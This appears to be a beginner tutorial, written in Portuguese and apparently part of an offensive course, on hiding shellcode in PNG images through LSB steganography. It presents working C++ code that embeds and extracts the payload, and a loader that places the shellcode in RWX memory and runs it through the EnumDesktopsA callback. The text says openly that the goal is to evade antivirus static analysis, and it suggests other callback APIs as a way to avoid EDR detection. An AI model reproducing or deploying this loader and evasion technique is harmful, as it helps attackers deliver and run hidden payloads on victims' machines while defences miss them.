# 📘 3.9 — Esteganografia PNG LSB: Ocultação de Shellcode em Imagens — Nível Iniciante

> **Objetivo:** Entender o que é esteganografia LSB, como funciona a ocultação de bits em pixels, como codar a incorporação e extração de shellcode em PNG, e como executar o shellcode a partir da imagem. Escrito para quem nunca ouviu falar de esteganografia ou de LSB.

---

## 🧩 1. O Conceito (com suas palavras)

**Esteganografia** é a arte de **esconder dados** dentro de outros dados. Diferente da criptografia (que **oculta o conteúdo**, fazendo os dados parecerem aleatórios), a esteganografia **oculta a existência**: os dados parecem um arquivo normal (ex: uma imagem PNG).

A **esteganografia LSB (Least Significant Bit)** é a técnica mais comum. Ela substitui o **bit menos significativo** de cada byte da imagem pelo bit do payload. Uma única alteração de bit por byte produz uma variação de cor de pixel de **±1** — **visualmente imperceptível** ao olho humano.

**Por que isso importa para você?**
Porque o shellcode **não está no `.exe`** (como no XOR/AES). Ele está **escondido dentro de uma imagem PNG**. O antivírus vê um PNG válido; o shellcode está **diluído** nos bits menos significativos dos pixels. A análise estática (assinatura de bytes) **falha**, porque o shellcode não está em texto claro.

**Analogia:** Imagine que você quer esconder uma mensagem em uma foto. Em vez de escrever a mensagem no verso da foto, você **altera ligeiramente a cor de cada pixel** (uma diferença de 1/255, que o olho não vê). A foto parece normal, mas a mensagem está lá.

---

## 🧠 2. A Lógica: Como o LSB Funciona (Passo a Passo)

### 2.1 Capacidade

Cada byte de imagem (8 bits) pode esconder **1 bit** de payload. Então, para esconder 1 byte de payload (8 bits), você precisa de **8 bytes de imagem**.

**Fórmula:**
```
image_bytes_needed = payload_size_bytes × 8
```

**Exemplo:** um shellcode de 276 bytes precisa de **2.208 bytes** de imagem (276 × 8).

### 2.2 Incorporação (Esconder o Payload)

Para cada bit do payload (na ordem **MSB primeiro**):

1. **Extrair o bit** do payload:
   ```
   bit = payload[bit_index / 8] >> (7 - (bit_index % 8)) & 1
   ```
   - `bit_index / 8` → qual byte do payload.
   - `7 - (bit_index % 8)` → qual bit dentro do byte (7 = MSB, 0 = LSB).
   - `& 1` → isola o bit.

2. **Substituir o LSB** do byte da imagem:
   ```
   new_byte = (image_byte & 0xFE) | extracted_bit
   ```
   - `& 0xFE` → máscara `11111110` → limpa o LSB, preservando os outros 7 bits.
   - `| extracted_bit` → define o LSB como o bit do payload.

### 2.3 Extração (Recuperar o Payload)

Para cada bit do payload (na ordem **MSB primeiro**):

1. **Ler o LSB** do byte da imagem:
   ```
   bit = image_byte & 1
   ```

2. **Reconstruir o byte** do payload:
   ```
   payload[bit_index / 8] |= bit << (7 - (bit_index % 8))
   ```
   - `bit << (7 - (bit_index % 8))` → coloca o bit na posição correta (MSB primeiro).
   - `|=` → acumula os bits no byte de saída.

### 2.4 O Cabeçalho PNG

O PNG tem um **cabeçalho mágico** de 8 bytes (`89 50 4E 47 0D 0A 1A 0A`). A incorporação e a extração **começam no byte 8** (após o cabeçalho), para não corromper o formato PNG.

**Atenção:** a técnica opera no **fluxo de bytes bruto** do arquivo (não nos pixels descompactados). A estrutura PNG é percorrida como uma **matriz de bytes plana** após ignorar o cabeçalho de 8 bytes.

---

## 💻 3. O Código: As Funções do LSB (Linha por Linha)

Aqui estão as funções essenciais do curso, explicadas linha por linha.

### 3.1 `hide_payload_in_png` — Incorpora o Payload

```cpp
void hide_payload_in_png(const char* input_png, const char* output_png,
                         const unsigned char* payload, size_t payload_size)
{
    // 1. Lê o PNG de entrada
    FILE* f = fopen(input_png, "rb");
    fseek(f, 0, SEEK_END);
    size_t img_size = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char* img = (unsigned char*)malloc(img_size);
    fread(img, 1, img_size, f);
    fclose(f);

    // 2. Verifica a capacidade
    if (img_size < PNG_HEADER_SIZE + payload_size * 8) {
        printf("Imagem pequena demais.\n");
        free(img);
        return;
    }

    // 3. Incorpora os bits do payload
    for (size_t bit_index = 0; bit_index < payload_size * 8; bit_index++) {
        unsigned char bit = (payload[bit_index / 8] >> (7 - (bit_index % 8))) & 1;
        img[PNG_HEADER_SIZE + bit_index] = (img[PNG_HEADER_SIZE + bit_index] & 0xFE) | bit;
    }

    // 4. Salva o PNG de saída
    FILE* out = fopen(output_png, "wb");
    fwrite(img, 1, img_size, out);
    fclose(out);

    free(img);
}
```

**O que cada linha faz:**
- `FILE* f = fopen(input_png, "rb");` → abre o PNG de entrada.
- `fseek` / `ftell` / `fread` → lê o PNG inteiro para um buffer `img`.
- `if (img_size < PNG_HEADER_SIZE + payload_size * 8)` → verifica se a imagem é grande o suficiente.
- `for (size_t bit_index = 0; bit_index < payload_size * 8; bit_index++)` → percorre cada bit do payload.
- `unsigned char bit = (payload[bit_index / 8] >> (7 - (bit_index % 8))) & 1;` → extrai o bit.
- `img[PNG_HEADER_SIZE + bit_index] = (img[PNG_HEADER_SIZE + bit_index] & 0xFE) | bit;` → substitui o LSB.
- `fwrite` → salva o PNG de saída.

### 3.2 `extract_payload_from_png` — Extrai o Payload

```cpp
void extract_payload_from_png(const char* stego_png,
                              unsigned char* payload, size_t payload_size)
{
    // 1. Lê o PNG estegografado
    FILE* f = fopen(stego_png, "rb");
    fseek(f, 0, SEEK_END);
    size_t img_size = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char* img = (unsigned char*)malloc(img_size);
    fread(img, 1, img_size, f);
    fclose(f);

    // 2. Zera o payload
    memset(payload, 0, payload_size);

    // 3. Extrai os bits
    for (size_t bit_index = 0; bit_index < payload_size * 8; bit_index++) {
        unsigned char bit = img[PNG_HEADER_SIZE + bit_index] & 1;
        payload[bit_index / 8] |= bit << (7 - (bit_index % 8));
    }

    free(img);
}
```

**O que cada linha faz:**
- `fopen` / `fseek` / `ftell` / `fread` → lê o PNG estegografado para `img`.
- `memset(payload, 0, payload_size);` → zera o payload.
- `for (size_t bit_index = 0; bit_index < payload_size * 8; bit_index++)` → percorre cada bit.
- `unsigned char bit = img[PNG_HEADER_SIZE + bit_index] & 1;` → lê o LSB.
- `payload[bit_index / 8] |= bit << (7 - (bit_index % 8));` → reconstrói o byte do payload.

### 3.3 Execução do Shellcode (EnumDesktopsA)

```cpp
void execute_shellcode(unsigned char* shellcode, size_t shellcode_size) {
    // 1. Aloca memória executável
    LPVOID exec = VirtualAlloc(NULL, shellcode_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    // 2. Copia o shellcode
    RtlMoveMemory(exec, shellcode, shellcode_size);

    // 3. Executa via EnumDesktopsA (callback = shellcode)
    HWINSTA hWinSta = GetProcessWindowStation();
    EnumDesktopsA(hWinSta, (DESKTOPENUMPROCA)exec, 0);
}
```

**O que cada linha faz:**
- `VirtualAlloc` → aloca memória com permissão **RWX** (leitura, escrita, execução).
- `RtlMoveMemory` → copia o shellcode para a memória alocada.
- `GetProcessWindowStation` → obtém o handle da estação de janela.
- `EnumDesktopsA(hWinSta, (DESKTOPENUMPROCA)exec, 0)` → chama a função `exec` (o shellcode) para cada desktop. O Windows chama o **callback** (o shellcode) e executa.

**Por que `EnumDesktopsA`?** Porque o parâmetro `DESKTOPENUMPROCA` é um **ponteiro de função**. O Windows chama essa função para cada desktop. Se você passa o endereço do shellcode, o Windows **chama o shellcode**. É uma forma de execução via **callback**.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio ou MinGW).
2. **Gere um PNG** de teste (pode ser qualquer PNG).
3. **Crie um shellcode de teste** (ex: `0x41, 0x42, 0x43, ...`).
4. **Rode `hide_payload_in_png`** para incorporar o shellcode no PNG.
5. **Abra o PNG estegografado** no visualizador de imagens. Ele deve parecer **normal** (a variação de cor é imperceptível).
6. **Rode `extract_payload_from_png`** para extrair o shellcode. O resultado deve ser **igual ao original**.
7. **Conclusão:** Se a imagem parece normal e o shellcode é extraído corretamente, você **entendeu** a esteganografia LSB.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **A imagem não abre:** você corrompeu o cabeçalho PNG. Verifique se a incorporação começa no byte 8 (`PNG_HEADER_SIZE`).
- **O shellcode extraído é diferente:** verifique se a ordem dos bits está correta (MSB primeiro) e se o `bit_index` está sendo calculado corretamente.
- **O EDR vê:** a alocação `VirtualAlloc(RWX)` + `RtlMoveMemory` + `EnumDesktopsA` (callback) é um **padrão suspeito conhecido**. Os EDRs detectam essa sequência. Além disso, a **análise de histograma LSB** no PNG revela anomalias estatísticas na distribuição LSB.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Esteganografia em JPEG:** estude como esconder dados em JPEG (mais complexo que PNG, pois a compressão altera os bits).
- **Esteganografia em áudio:** estude como esconder dados em arquivos WAV/MP3.
- **Esteganografia em rede:** estude como esconder dados em pacotes de rede (ex: DNS, ICMP).
- **Execução alternativa:** substitua `EnumDesktopsA` por outras APIs de callback (`EnumChildWindows`, `EnumSystemLocalesA`, etc.) para evitar a detecção.

